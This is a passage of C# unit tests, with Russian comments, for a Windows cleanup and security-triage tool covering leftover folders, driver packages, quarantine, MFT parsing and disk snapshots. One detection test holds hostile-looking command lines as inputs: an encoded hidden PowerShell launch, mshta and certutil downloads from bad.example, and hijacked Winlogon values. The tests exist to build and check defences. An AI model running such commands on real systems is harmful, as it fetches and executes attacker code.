            // Свежий хвост (< 30 дн) — должен отсекаться
            string freshDir = Path.Combine(root, "FreshAppCandidate");
            Directory.CreateDirectory(freshDir);
            string freshFile = Path.Combine(freshDir, "d.bin");
            File.WriteAllBytes(freshFile, payload);
            File.SetLastWriteTimeUtc(freshFile, fresh5);

            // Старый хвост (> 90 дн + артефакт .log) — High confidence, без сохранений
            string highDir = Path.Combine(root, "OldDeadApp");
            Directory.CreateDirectory(Path.Combine(highDir, "Logs"));
            string highFile = Path.Combine(highDir, "Logs\\app.log");
            File.WriteAllBytes(highFile, payload);
            File.SetLastWriteTimeUtc(highFile, old120);

            // Хвост с сохранениями (60 дн + Saves\slot1.sav) — Medium confidence, HasSavesWarning=true
            string saveDir = Path.Combine(root, "OldIndieGame");
            Directory.CreateDirectory(Path.Combine(saveDir, "Saves"));
            string saveFile = Path.Combine(saveDir, "Saves\\slot1.sav");
            File.WriteAllBytes(saveFile, payload);
            File.SetLastWriteTimeUtc(saveFile, old60);

            HashSet<string> alive = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            alive.Add("ActiveStudioPro");

            List<LeftoverEntry> found = LeftoverHunter.ScanDirectoriesForTest(
                new List<string> { root },
                alive,
                1024,
                30,
                CancellationToken.None);

            if (found.Count != 2)
            {
                throw new Exception("LeftoverHunter должен найти ровно 2 хвоста (OldDeadApp и OldIndieGame), найдено: " + found.Count);
            }

            LeftoverEntry deadApp = null;
            LeftoverEntry indieGame = null;
            for (int i = 0; i < found.Count; i++)
            {
                if (string.Equals(found[i].FolderName, "OldDeadApp", StringComparison.OrdinalIgnoreCase)) deadApp = found[i];
                if (string.Equals(found[i].FolderName, "OldIndieGame", StringComparison.OrdinalIgnoreCase)) indieGame = found[i];
            }

            if (deadApp == null || !string.Equals(deadApp.Confidence, "High", StringComparison.Ordinal) || deadApp.HasSavesWarning)
            {
                throw new Exception("OldDeadApp должен иметь Confidence=High и HasSavesWarning=false.");
            }
            if (indieGame == null || !indieGame.HasSavesWarning)
            {
                throw new Exception("OldIndieGame обязан иметь HasSavesWarning=true (Saves\\slot1.sav).");
            }
        }

        private static void TestDriverStoreAndCompactOs()
        {
            string mockEn =
                "Microsoft PnP Utility\r\n\r\n" +
                "Published Name:     oem48.inf\r\n" +
                "Original Name:      nv_dispi.inf\r\n" +
                "Provider Name:      NVIDIA\r\n" +
                "Class Name:         Display\r\n" +
                "Class GUID:         {4d36e968-e325-11ce-bfc1-08002be10318}\r\n" +
                "Driver Version:     01/15/2026 32.0.15.6603\r\n\r\n" +
                "Published Name:     oem12.inf\r\n" +
                "Original Name:      nv_dispi.inf\r\n" +
                "Provider Name:      NVIDIA\r\n" +
                "Class Name:         Display\r\n" +
                "Class GUID:         {4d36e968-e325-11ce-bfc1-08002be10318}\r\n" +
                "Driver Version:     05/10/2024 31.0.15.5244\r\n\r\n" +
                "Published Name:     oem99.inf\r\n" +
                "Original Name:      usbprint.inf\r\n" +
                "Provider Name:      PrinterVendor\r\n" +
                "Class Name:         Printer\r\n" +
                "Class GUID:         {4d36e979-e325-11ce-bfc1-08002be10318}\r\n" +
                "Driver Version:     03/01/2022 10.0.19041.1\r\n\r\n" +
                "Published Name:     oem55.inf\r\n" +
                "Original Name:      bios_fw.inf\r\n" +
                "Provider Name:      VendorBIOS\r\n" +
                "Class Name:         Firmware\r\n" +
                "Class GUID:         {f2e7dd72-6468-4e36-b6f1-6488f42c1b52}\r\n" +
                "Driver Version:     01/01/2023 1.0.0.1\r\n\r\n" +
                "Published Name:     oem56.inf\r\n" +
                "Original Name:      bios_fw.inf\r\n" +
                "Provider Name:      VendorBIOS\r\n" +
                "Class Name:         Firmware\r\n" +
                "Class GUID:         {f2e7dd72-6468-4e36-b6f1-6488f42c1b52}\r\n" +
                "Driver Version:     01/01/2025 2.0.0.1\r\n";

            string mockRu =
                "Утилита Microsoft PnP\r\n\r\n" +
                "Опубликованное имя:     oem48.inf\r\n" +
                "Исходное имя:           nv_dispi.inf\r\n" +
                "Имя поставщика:         NVIDIA\r\n" +
                "Имя класса:             Display\r\n" +
                "GUID класса:            {4d36e968-e325-11ce-bfc1-08002be10318}\r\n" +
                "Версия драйвера:        15.01.2026 32.0.15.6603\r\n\r\n" +
                "Опубликованное имя:     oem12.inf\r\n" +
                "Исходное имя:           nv_dispi.inf\r\n" +
                "Имя поставщика:         NVIDIA\r\n" +
                "Имя класса:             Display\r\n" +
                "GUID класса:            {4d36e968-e325-11ce-bfc1-08002be10318}\r\n" +
                "Версия драйвера:        10.05.2024 31.0.15.5244\r\n\r\n" +
                "Опубликованное имя:     oem99.inf\r\n" +
                "Исходное имя:           usbprint.inf\r\n" +
                "Имя поставщика:         PrinterVendor\r\n" +
                "Имя класса:             Printer\r\n" +
                "GUID класса:            {4d36e979-e325-11ce-bfc1-08002be10318}\r\n" +
                "Версия драйвера:        01.03.2022 10.0.19041.1\r\n\r\n" +
                "Опубликованное имя:     oem55.inf\r\n" +
                "Исходное имя:           bios_fw.inf\r\n" +
                "Имя поставщика:         VendorBIOS\r\n" +
                "Имя класса:             Firmware\r\n" +
                "GUID класса:            {f2e7dd72-6468-4e36-b6f1-6488f42c1b52}\r\n" +
                "Версия драйвера:        01.01.2023 1.0.0.1\r\n\r\n" +
                "Опубликованное имя:     oem56.inf\r\n" +
                "Исходное имя:           bios_fw.inf\r\n" +
                "Имя поставщика:         VendorBIOS\r\n" +
                "Имя класса:             Firmware\r\n" +
                "GUID класса:            {f2e7dd72-6468-4e36-b6f1-6488f42c1b52}\r\n" +
                "Версия драйвера:        01.01.2025 2.0.0.1\r\n";

            HashSet<string> active = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            active.Add("oem48.inf");

            string[] samples = new string[] { mockEn, mockRu };
            for (int s = 0; s < samples.Length; s++)
            {
                List<DriverPackageEntry> parsed = DriverStoreCleaner.ParsePnpUtilOutput(samples[s]);
                if (parsed.Count != 5)
                {
                    throw new Exception("ParsePnpUtilOutput ожидал 5 пакетов, получил: " + parsed.Count);
                }

                List<DriverPackageEntry> safe = DriverStoreCleaner.SelectSafeOldDuplicates(parsed, active);
                if (safe.Count != 1 || !string.Equals(safe[0].PublishedName, "oem12.inf", StringComparison.OrdinalIgnoreCase))
                {
                    throw new Exception("SelectSafeOldDuplicates обязан выбрать строго oem12.inf, выбрано: " + safe.Count);
                }
            }

            string status;
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("The system is in the Compact state.", out status) != CompactOsState.Compact)
                throw new Exception("CompactOS EN Compact не распознан.");
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("The system is not in the Compact state.", out status) != CompactOsState.NotCompact)
                throw new Exception("CompactOS EN NotCompact не распознан.");
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("The system is not in the Compact state because Windows has determined that it is not beneficial for this system.", out status) != CompactOsState.NotBeneficial)
                throw new Exception("CompactOS EN NotBeneficial не распознан.");
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("Система находится в сжатом состоянии.", out status) != CompactOsState.Compact)
                throw new Exception("CompactOS RU Compact не распознан.");
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("Система не находится в сжатом состоянии.", out status) != CompactOsState.NotCompact)
                throw new Exception("CompactOS RU NotCompact не распознан.");
            if (DriverStoreCleaner.ParseCompactOsQueryOutput("Сжатие нецелесообразно для этой системы.", out status) != CompactOsState.NotBeneficial)
                throw new Exception("CompactOS RU NotBeneficial не распознан.");
        }

        private static void TestSecurityTriageV5Heuristics()
        {
            string shellIssue, uiIssue;
            if (!SecurityTriage.AnalyzeWinlogonValues("explorer.exe", @"C:\Windows\system32\userinit.exe,", out shellIssue, out uiIssue))
            {
                throw new Exception("Эталонные значения Winlogon не должны давать замечаний.");
            }
            if (SecurityTriage.AnalyzeWinlogonValues("explorer.exe, evil.exe", @"C:\Windows\system32\userinit.exe, C:\Temp\drop.exe", out shellIssue, out uiIssue) ||
                string.IsNullOrEmpty(shellIssue) || string.IsNullOrEmpty(uiIssue))
            {
                throw new Exception("Подменённые Winlogon Shell и Userinit обязаны детектироваться.");
            }

            if (!SecurityTriage.IsSuspiciousCommandLine("powershell.exe -nop -w hidden -enc SQBFAFgA") ||
                !SecurityTriage.IsSuspiciousCommandLine("mshta http://bad.example/p.hta") ||
                !SecurityTriage.IsSuspiciousCommandLine("certutil -urlcache -f http://bad.example/a.exe") ||
                !SecurityTriage.IsSuspiciousCommandLine(@"rundll32.exe C:\ProgramData\x.dll,Entry"))
            {
                throw new Exception("IsSuspiciousCommandLine пропустил опасную LOLBin-команду.");
            }
            if (SecurityTriage.IsSuspiciousCommandLine(@"C:\Program Files\MyApp\app.exe --minimized"))
            {
                throw new Exception("IsSuspiciousCommandLine дал ложное срабатывание на обычную команду.");
            }

            if (!SecurityTriage.IsCriticalWindowsService("WinDefend") ||
                !SecurityTriage.IsCriticalWindowsService("RpcSs") ||
                !SecurityTriage.IsCriticalWindowsService("EventLog") ||
                SecurityTriage.IsCriticalWindowsService("SuspiciousMinerSvc"))
            {
                throw new Exception("IsCriticalWindowsService работает некорректно.");
            }

            if (!FileUnlocker.IsCriticalSystemProcess("lsass.exe", 700) ||
                !FileUnlocker.IsCriticalSystemProcess("csrss", 500) ||
                !FileUnlocker.IsCriticalSystemProcess("System", 4) ||
                !FileUnlocker.IsCriticalSystemProcess("anything", Process.GetCurrentProcess().Id) ||
                FileUnlocker.IsCriticalSystemProcess("notepad.exe", 999999))
            {
                throw new Exception("IsCriticalSystemProcess работает некорректно.");
            }

            string subKey;
            if (!SecurityTriage.IsAllowedIfeoKey(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskmgr.exe", out subKey) ||
                !SecurityTriage.IsAllowedIfeoKey(@"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\SilentProcessExit\cmd.exe", out subKey) ||
                SecurityTriage.IsAllowedIfeoKey(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskmgr.exe\Nested", out subKey) ||
                SecurityTriage.IsAllowedIfeoKey(@"HKLM\SYSTEM\CurrentControlSet\Services\WinDefend", out subKey))
            {
                throw new Exception("IsAllowedIfeoKey работает некорректно.");
            }

            RegistryHive hive;
            if (!SecurityTriage.IsAllowedBrowserPolicyKey(@"HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist", out hive, out subKey) ||
                hive != RegistryHive.LocalMachine ||
                !SecurityTriage.IsAllowedBrowserPolicyKey(@"HKCU\SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForcelist", out hive, out subKey) ||
                hive != RegistryHive.CurrentUser ||
                SecurityTriage.IsAllowedBrowserPolicyKey(@"HKLM\SOFTWARE\Policies\Google\Chrome", out hive, out subKey))
            {
                throw new Exception("IsAllowedBrowserPolicyKey работает некорректно.");
            }
        }

        private static void TestFileUnlockerAndRebootGuard(string sandbox)
        {
            string dir = Path.Combine(sandbox, "unlocker_test");
            string realTargetDir = Path.Combine(dir, "real_dir");
            string linkDir = Path.Combine(dir, "link_dir");
            Directory.CreateDirectory(realTargetDir);

            string lockedFile = Path.Combine(realTargetDir, "locked_sample.dat");
            File.WriteAllText(lockedFile, "lock-test-data");

            int selfPid = Process.GetCurrentProcess().Id;
            bool foundSelf = false;
            bool selfMarkedCritical = false;

            using (FileStream fs = new FileStream(lockedFile, FileMode.Open, FileAccess.ReadWrite, FileShare.None))
            {
                List<LockingProcessInfo> lockers = FileUnlocker.GetLockingProcesses(lockedFile);
                for (int i = 0; i < lockers.Count; i++)
                {
                    if (lockers[i].Pid == selfPid)
                    {
                        foundSelf = true;
                        selfMarkedCritical = lockers[i].IsCriticalSystem;
                        break;
                    }
                }
            }

            if (!foundSelf)
            {
                throw new Exception("Restart Manager (GetLockingProcesses) не обнаружил собственный PID, удерживающий файл.");
            }
            if (!selfMarkedCritical)
            {
                throw new Exception("Собственный процесс обязан помечаться как IsCriticalSystem=true.");
            }

            string reason;
            if (FileUnlocker.CanScheduleDeleteOnReboot(@"C:\Windows\System32\cmd.exe", out reason))
            {
                throw new Exception("CanScheduleDeleteOnReboot обязан отклонять C:\\Windows\\System32\\cmd.exe!");
            }

            string desktopFake = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory), "do_not_delete.txt");
            if (FileUnlocker.CanScheduleDeleteOnReboot(desktopFake, out reason))
            {
                throw new Exception("CanScheduleDeleteOnReboot обязан отклонять файлы на Desktop!");
            }

            if (!FileUnlocker.CanScheduleDeleteOnReboot(lockedFile, out reason))
            {
                throw new Exception("CanScheduleDeleteOnReboot неожиданно отклонил обычный тестовый файл: " + reason);
            }

            string cmdOut;
            try
            {
                SystemInspectors.RunProcessCapture("cmd.exe", "/c mklink /J \"" + linkDir + "\" \"" + realTargetDir + "\"", 5000, out cmdOut);
                string fileViaLink = Path.Combine(linkDir, "locked_sample.dat");
                if (NativeWin32.HasReparsePointInPath(fileViaLink) &&
                    FileUnlocker.CanScheduleDeleteOnReboot(fileViaLink, out reason))
                {
                    throw new Exception("CanScheduleDeleteOnReboot обязан отклонять путь через junction/симлинк!");
                }
            }
            finally
            {
                if (NativeWin32.ExistsSafe(linkDir))
                {
                    try { SystemInspectors.RunProcessCapture("cmd.exe", "/c rmdir \"" + linkDir + "\"", 5000, out cmdOut); } catch { }
                }
            }
        }

        private static void TestQuarantineFullCycle(string sandbox)
        {
            string dir = Path.Combine(sandbox, "quarantine_test");
            string qDir = Path.Combine(dir, "qstore");
            Directory.CreateDirectory(dir);

            string fakeExe = Path.Combine(dir, "fake_threat.exe");
            byte[] originalBytes = new byte[128];
            originalBytes[0] = (byte)'M';
            originalBytes[1] = (byte)'Z';
            for (int i = 2; i < originalBytes.Length; i++)
            {
                originalBytes[i] = (byte)((i * 37) & 0xFF);
            }
            File.WriteAllBytes(fakeExe, originalBytes);

            string sysReason;
            if (QuarantineManager.CanQuarantineFile(@"C:\Windows\System32\notepad.exe", out sysReason))
            {
                throw new Exception("QuarantineManager обязан отклонять C:\\Windows\\System32\\notepad.exe!");
            }

            QuarantineEntry entry;
            string msg;
            if (!QuarantineManager.QuarantineFile(fakeExe, qDir, "Тест", "Фиктивная угроза", "UnitTest", out entry, out msg) || entry == null)
            {
                throw new Exception("QuarantineFile завершился ошибкой: " + msg);
            }

            if (File.Exists(fakeExe))
            {
                throw new Exception("Оригинальный файл должен быть удалён после помещения в Карантин.");
            }
            if (!File.Exists(entry.QuarantinePath) || !File.Exists(entry.MetaPath))
            {
                throw new Exception("Файлы .quarantine и .meta обязаны существовать.");
            }

            byte[] qBytes = File.ReadAllBytes(entry.QuarantinePath);
            if (qBytes.Length != originalBytes.Length + 4 ||
                qBytes[0] != (byte)'D' || qBytes[1] != (byte)'T' || qBytes[2] != (byte)'Q' || qBytes[3] != (byte)'1')
            {
                throw new Exception("Файл в Карантине обязан иметь заголовок DTQ1 и корректную длину.");
            }
            if (string.IsNullOrEmpty(entry.Sha256) || entry.Sha256.Length != 64)
            {
                throw new Exception("В метаданных Карантина отсутствует корректный SHA-256.");
            }

            List<QuarantineEntry> listed = QuarantineManager.ListEntries(qDir);
            if (listed.Count != 1 || !string.Equals(listed[0].Sha256, entry.Sha256, StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("ListEntries не вернул сохранённую запись Карантина.");
            }

            if (!QuarantineManager.RestoreFile(listed[0], out msg))
            {
                throw new Exception("RestoreFile завершился ошибкой: " + msg);
            }

            if (!File.Exists(fakeExe))
            {
                throw new Exception("Восстановленный файл не найден по исходному пути.");
            }
            byte[] restoredBytes = File.ReadAllBytes(fakeExe);
            if (restoredBytes.Length != originalBytes.Length)
            {
                throw new Exception("Размер восстановленного файла не совпадает с оригиналом.");
            }
            for (int i = 0; i < originalBytes.Length; i++)
            {
                if (restoredBytes[i] != originalBytes[i])
                {
                    throw new Exception("Побайтовое расхождение при восстановлении из Карантина на позиции " + i);
                }
            }
        }

        private static void TestTrustStoreV5RoundTrip(string sandbox)
        {
            SecurityRemediationKind[] newKinds = new SecurityRemediationKind[]
            {
                SecurityRemediationKind.RemoveWmiSubscription,
                SecurityRemediationKind.RemoveIfeoHijack,
                SecurityRemediationKind.RestoreWinlogonValue,
                SecurityRemediationKind.ClearAppInitDlls,
                SecurityRemediationKind.DisableSuspiciousService,
                SecurityRemediationKind.RemoveBrowserForceExtension,
                SecurityRemediationKind.DisableSystemProxy,
                SecurityRemediationKind.QuarantineFile
            };

            List<string> expectedKeys = new List<string>();
            for (int i = 0; i < newKinds.Length; i++)
            {
                if (!TrustStore.IsTrustableKind(newKinds[i]))
                {
                    throw new Exception("TrustStore.IsTrustableKind должен разрешать " + newKinds[i]);
                }

                SecurityFinding f = new SecurityFinding();
                f.RemediationKind = newKinds[i];
                f.RemediationTarget = "Target_" + i;
                f.RemediationSubTarget = "Sub_" + i;
                string key = TrustStore.BuildKey(f);
                if (string.IsNullOrEmpty(key))
                {
                    throw new Exception("TrustStore.BuildKey вернул пустой ключ для " + newKinds[i]);
                }
                expectedKeys.Add(key);
            }

            if (TrustStore.IsTrustableKind(SecurityRemediationKind.TerminateProcess))
            {
                throw new Exception("TerminateProcess обязан оставаться не-доверяемым (PID эфемерен)!");
            }

            string trustIni = Path.Combine(sandbox, "trust_v5_test.ini");
            TrustStore.Save(trustIni, expectedKeys);
            HashSet<string> loaded = TrustStore.Load(trustIni);

            if (loaded.Count != expectedKeys.Count)
            {
                throw new Exception("TrustStore round-trip: ожидалось " + expectedKeys.Count + " записей, загружено: " + loaded.Count);
            }
            for (int i = 0; i < expectedKeys.Count; i++)
            {
                if (!loaded.Contains(expectedKeys[i]))
                {
                    throw new Exception("TrustStore round-trip потерял ключ: " + expectedKeys[i]);
                }
            }
        }

        private static void WriteUInt16LE(byte[] buf, int pos, ushort value)
        {
            buf[pos] = (byte)(value & 0xFF);
            buf[pos + 1] = (byte)((value >> 8) & 0xFF);
        }

        private static void WriteInt32LE(byte[] buf, int pos, int value)
        {
            buf[pos] = (byte)(value & 0xFF);
            buf[pos + 1] = (byte)((value >> 8) & 0xFF);
            buf[pos + 2] = (byte)((value >> 16) & 0xFF);
            buf[pos + 3] = (byte)((value >> 24) & 0xFF);
        }

        private static void WriteUInt32LE(byte[] buf, int pos, uint value)
        {
            WriteInt32LE(buf, pos, (int)value);
        }

        private static void WriteInt64LE(byte[] buf, int pos, long value)
        {
            WriteUInt32LE(buf, pos, (uint)(value & 0xFFFFFFFFL));
            WriteUInt32LE(buf, pos + 4, (uint)((value >> 32) & 0xFFFFFFFFL));
        }

        private static void TestMftFastScannerAndTreemap()
        {
            byte[] rec = new byte[1024];
            // Сигнатура "FILE"
            rec[0] = (byte)'F';
            rec[1] = (byte)'I';
            rec[2] = (byte)'L';
            rec[3] = (byte)'E';

            ushort usaOffset = 0x30;
            ushort usaCount = 3; // USN + 2 сектора по 512 байт
            ushort firstAttrOffset = 0x38;
            ushort flags = 0x0001; // InUse = true, IsDirectory = false
            uint expectedFrn = 12345;
            long expectedParentFrn = 555;
            long expectedAllocSize = 1048576; // 1 МБ
            string expectedName = "sample_video.mp4";

            WriteUInt16LE(rec, 0x04, usaOffset);
            WriteUInt16LE(rec, 0x06, usaCount);
            WriteUInt16LE(rec, 0x14, firstAttrOffset);
            WriteUInt16LE(rec, 0x16, flags);
            WriteUInt32LE(rec, 0x18, 1024); // usedSize
            WriteUInt32LE(rec, 0x1C, 1024); // allocSize
            WriteInt64LE(rec, 0x20, 0);     // baseRef = 0 (не extension)
            WriteUInt32LE(rec, 0x2C, expectedFrn);

            // Атрибут 1: $FILE_NAME (0x30), resident
            int pos = firstAttrOffset;
            byte[] nameBytes = Encoding.Unicode.GetBytes(expectedName);
            int fnValLen = 66 + nameBytes.Length;
            int fnAttrLen = (24 + fnValLen + 7) & ~7;
            WriteUInt32LE(rec, pos, 0x30);
            WriteInt32LE(rec, pos + 4, fnAttrLen);
            rec[pos + 8] = 0; // resident
            rec[pos + 9] = 0; // unnamed
            WriteInt32LE(rec, pos + 16, fnValLen);
            WriteUInt16LE(rec, pos + 20, 24);
            int fnContent = pos + 24;
            WriteInt64LE(rec, fnContent + 0, (3L << 48) | expectedParentFrn); // parent ref + seq
            WriteInt64LE(rec, fnContent + 40, expectedAllocSize);
            rec[fnContent + 64] = (byte)expectedName.Length;
            rec[fnContent + 65] = 3; // Win32 & DOS
            Buffer.BlockCopy(nameBytes, 0, rec, fnContent + 66, nameBytes.Length);
            pos += fnAttrLen;

            // Атрибут 2: $DATA (0x80), non-resident, unnamed
            int dataAttrLen = 64;
            WriteUInt32LE(rec, pos, 0x80);
            WriteInt32LE(rec, pos + 4, dataAttrLen);
            rec[pos + 8] = 1; // non-resident
            rec[pos + 9] = 0; // unnamed
            WriteUInt16LE(rec, pos + 12, 0); // flags
            WriteInt64LE(rec, pos + 16, 0); // startVcn = 0
            WriteUInt16LE(rec, pos + 32, 64); // mapping pairs offset
            WriteInt64LE(rec, pos + 40, expectedAllocSize);
            WriteInt64LE(rec, pos + 48, 1000000);
            pos += dataAttrLen;

            // Маркер конца атрибутов
            WriteUInt32LE(rec, pos, 0xFFFFFFFF);

            // USA fixup: записываем USN в оба конца секторов (510..511 и 1022..1023)
            ushort usn = 0x5A3C;
            WriteUInt16LE(rec, usaOffset, usn);
            WriteUInt16LE(rec, usaOffset + 2, 0x1122); // реальные байты конца 1-го сектора
            WriteUInt16LE(rec, usaOffset + 4, 0x3344); // реальные байты конца 2-го сектора
            WriteUInt16LE(rec, 510, usn);
            WriteUInt16LE(rec, 1022, usn);

            long frn;
            long parentFrn;
            string name;
            long allocatedSize;
            bool isDirectory;
            if (!MftFastScanner.ParseSyntheticMftRecord(rec, 512, out frn, out parentFrn, out name, out allocatedSize, out isDirectory))
            {
                throw new Exception("ParseSyntheticMftRecord вернул false на валидной 1024-байтной MFT-записи.");
            }
            if (frn != expectedFrn || parentFrn != expectedParentFrn ||
                !string.Equals(name, expectedName, StringComparison.Ordinal) ||
                allocatedSize != expectedAllocSize || isDirectory)
            {
                throw new Exception(string.Format("Неверные поля MFT: frn={0}, parent={1}, name={2}, alloc={3}, isDir={4}",
                    frn, parentFrn, name, allocatedSize, isDirectory));
            }

            // Повреждённый USA fixup обязан отклоняться
            byte[] badRec = new byte[1024];
            Buffer.BlockCopy(rec, 0, badRec, 0, 1024);
            WriteUInt16LE(badRec, 510, 0xDEAD);
            if (MftFastScanner.ParseSyntheticMftRecord(badRec, 512, out frn, out parentFrn, out name, out allocatedSize, out isDirectory))
            {
                throw new Exception("ParseSyntheticMftRecord должен отклонять запись с повреждённым USA fixup.");
            }

            // Проверка BuildTreemapFromFolderSizes (иерархия + агрегация мелочи в 'Прочие файлы')
            Dictionary<string, Tuple<long, long>> map = new Dictionary<string, Tuple<long, long>>(StringComparer.OrdinalIgnoreCase);
            long mb = 1024L * 1024L;
            map[@"C:\Games"] = Tuple.Create(600L * mb, 200L);
            map[@"C:\Games\RPG"] = Tuple.Create(500L * mb, 150L);
            map[@"C:\Users"] = Tuple.Create(300L * mb, 250L);
            map[@"C:\TinyDir"] = Tuple.Create(1L * mb, 5L); // < 0.3% от 1000 МБ -> уйдёт в 'Прочие файлы'

            TreemapNode root = MftFastScanner.BuildTreemapFromFolderSizes("C:\\", 1000L * mb, 500L, map);
            if (root == null || root.Children.Count < 3)
            {
                throw new Exception("BuildTreemapFromFolderSizes вернул некорректное дерево.");
            }
            if (!string.Equals(root.Children[0].Name, "Games", StringComparison.OrdinalIgnoreCase) ||
                root.Children[0].SizeBytes != 600L * mb)
            {
                throw new Exception("Первым дочерним узлом Treemap должна быть папка Games (600 МБ).");
            }
            if (root.Children[0].Children.Count == 0 ||
                !string.Equals(root.Children[0].Children[0].Name, "RPG", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("Вложенная папка Games\\RPG не попала в Treemap.");
            }
            bool hasOther = false;
            for (int i = 0; i < root.Children.Count; i++)
            {
                if (string.Equals(root.Children[i].Name, "Прочие файлы", StringComparison.Ordinal))
                {
                    hasOther = true;
                    break;
                }
            }
            if (!hasOther)
            {
                throw new Exception("BuildTreemapFromFolderSizes не сгруппировал мелкие узлы в 'Прочие файлы'.");
            }
        }

        private static void TestDiskSnapshotDiff(string sandbox)
        {
            string snapDir = Path.Combine(sandbox, "snapshots_diff_test");
            Directory.CreateDirectory(snapDir);
            long mb = 1024L * 1024L;

            List<FolderEntry> snap1 = new List<FolderEntry>
            {
                new FolderEntry { Path = @"C:\Games", DisplayName = "Games", SizeBytes = 200L * mb },
                new FolderEntry { Path = @"C:\Logs", DisplayName = "Logs", SizeBytes = 100L * mb },
                new FolderEntry { Path = @"C:\Static", DisplayName = "Static", SizeBytes = 50L * mb }
            };
            DiskDiffReport first = DiskSnapshotDiff.ComputeDiff("C:\\", snap1, snapDir);
            if (first == null || first.GrownFolders.Count != 0 || first.ShrunkFolders.Count != 0)
            {
                throw new Exception("Первый снимок без предыдущего не должен содержать дельт.");
            }

            List<FolderEntry> snap2 = new List<FolderEntry>
            {
                new FolderEntry { Path = @"C:\Games", DisplayName = "Games", SizeBytes = 250L * mb }, // +50 МБ
                new FolderEntry { Path = @"C:\Logs", DisplayName = "Logs", SizeBytes = 70L * mb },   // -30 МБ
                new FolderEntry { Path = @"C:\Static", DisplayName = "Static", SizeBytes = 52L * mb } // +2 МБ (<10 МБ)
            };
            DiskDiffReport diff = DiskSnapshotDiff.ComputeDiff("C:\\", snap2, snapDir);
            if (diff == null || diff.GrownFolders.Count != 1 || diff.ShrunkFolders.Count != 1)
            {
                throw new Exception(string.Format("Неверное число дельт DiskSnapshotDiff: grown={0}, shrunk={1}",
                    diff != null ? diff.GrownFolders.Count : -1,
                    diff != null ? diff.ShrunkFolders.Count : -1));
            }
            if (!string.Equals(diff.GrownFolders[0].Path, @"C:\Games", StringComparison.OrdinalIgnoreCase) ||
                diff.GrownFolders[0].DeltaBytes != 50L * mb)
            {
                throw new Exception("GrownFolders неверно определил рост C:\\Games (+50 МБ).");
            }
            if (!string.Equals(diff.ShrunkFolders[0].Path, @"C:\Logs", StringComparison.OrdinalIgnoreCase) ||
                diff.ShrunkFolders[0].DeltaBytes != -30L * mb)
            {
                throw new Exception("ShrunkFolders неверно определил сжатие C:\\Logs (-30 МБ).");
            }
        }

        private static void TestColdStorageAnalyzer(string sandbox)
        {
            string archDir = Path.Combine(sandbox, "cold_archives_test");
            Directory.CreateDirectory(archDir);

            DateTime oldDate = DateTime.UtcNow.AddDays(-45);

            // 1. Распакованный архив: bigpack.zip (100 КБ) + папка bigpack (90 КБ >= 80%)
            string unpackedZip = Path.Combine(archDir, "bigpack.zip");
            string unpackedFolder = Path.Combine(archDir, "bigpack");
            Directory.CreateDirectory(unpackedFolder);
            File.WriteAllBytes(unpackedZip, new byte[100 * 1024]);
            File.SetLastWriteTimeUtc(unpackedZip, oldDate);
            File.WriteAllBytes(Path.Combine(unpackedFolder, "payload.bin"), new byte[90 * 1024]);

            // 2. Одиночный архив без папки — НЕ должен попадать
            string soloZip = Path.Combine(archDir, "standalone.zip");
            File.WriteAllBytes(soloZip, new byte[100 * 1024]);
            File.SetLastWriteTimeUtc(soloZip, oldDate);

            // 3. Архив с маленькой папкой (<80%) — НЕ должен попадать
            string smallZip = Path.Combine(archDir, "partial.zip");
            string smallFolder = Path.Combine(archDir, "partial");
            Directory.CreateDirectory(smallFolder);
            File.WriteAllBytes(smallZip, new byte[100 * 1024]);
            File.SetLastWriteTimeUtc(smallZip, oldDate);
            File.WriteAllBytes(Path.Combine(smallFolder, "tiny.bin"), new byte[20 * 1024]);

            List<UnpackedArchiveEntry> found = ColdStorageAnalyzer.FindUnpackedArchivesInDirectory(archDir, 50 * 1024, 30);
            if (found.Count != 1 || !found[0].ArchivePath.EndsWith("bigpack.zip", StringComparison.OrdinalIgnoreCase))
            {
                throw new Exception("FindUnpackedArchivesInDirectory должен найти ровно 1 распакованный архив bigpack.zip (найдено: " + found.Count + ").");
            }
            if (found[0].FolderBytes < 80 * 1024)
            {
                throw new Exception("Неверный размер распакованной папки: " + found[0].FolderBytes);
            }

            // 4. ColdStorageAccumulator (>1 года / >2 лет + пропуск свежих и системных)
            DateTime nowUtc = DateTime.UtcNow;
            ColdStorageAccumulator acc = new ColdStorageAccumulator(nowUtc);
            long mb = 1024L * 1024L;
            acc.AddFile(@"C:\Media", "clip.mkv", 100L * mb, nowUtc.AddDays(-400), nowUtc.AddDays(-400));
            acc.AddFile(@"C:\Photos", "shot.cr2", 50L * mb, nowUtc.AddDays(-800), nowUtc.AddDays(-800));
            acc.AddFile(@"C:\Media", "fresh.mp4", 500L * mb, nowUtc.AddDays(-10), nowUtc.AddDays(-10));
            acc.AddFile(@"C:\Windows\System32", "old.bin", 80L * mb, nowUtc.AddDays(-900), nowUtc.AddDays(-900));

            List<ColdStorageBucket> buckets = acc.BuildBuckets();
            if (buckets.Count != 2)
            {
                throw new Exception("ColdStorageAccumulator: ожидалось 2 бакета (Видео и Фото), получено: " + buckets.Count);
            }
            if (!string.Equals(buckets[0].Category, "Видео", StringComparison.Ordinal) ||
                buckets[0].BytesOver1Year != 100L * mb || buckets[0].BytesOver2Years != 0 || buckets[0].FileCount != 1)
            {
                throw new Exception("Неверные счётчики бакета Видео (>1 года, но <=2 лет).");
            }
            if (!string.Equals(buckets[1].Category, "Фото и RAW", StringComparison.Ordinal) ||
                buckets[1].BytesOver1Year != 50L * mb || buckets[1].BytesOver2Years != 50L * mb || buckets[1].FileCount != 1)
            {
                throw new Exception("Неверные счётчики бакета Фото и RAW (>2 лет).");
            }
        }

        private static void TestWofFolderCompressor(string sandbox)
        {
            string compDir = Path.Combine(sandbox, "wof_compressible");
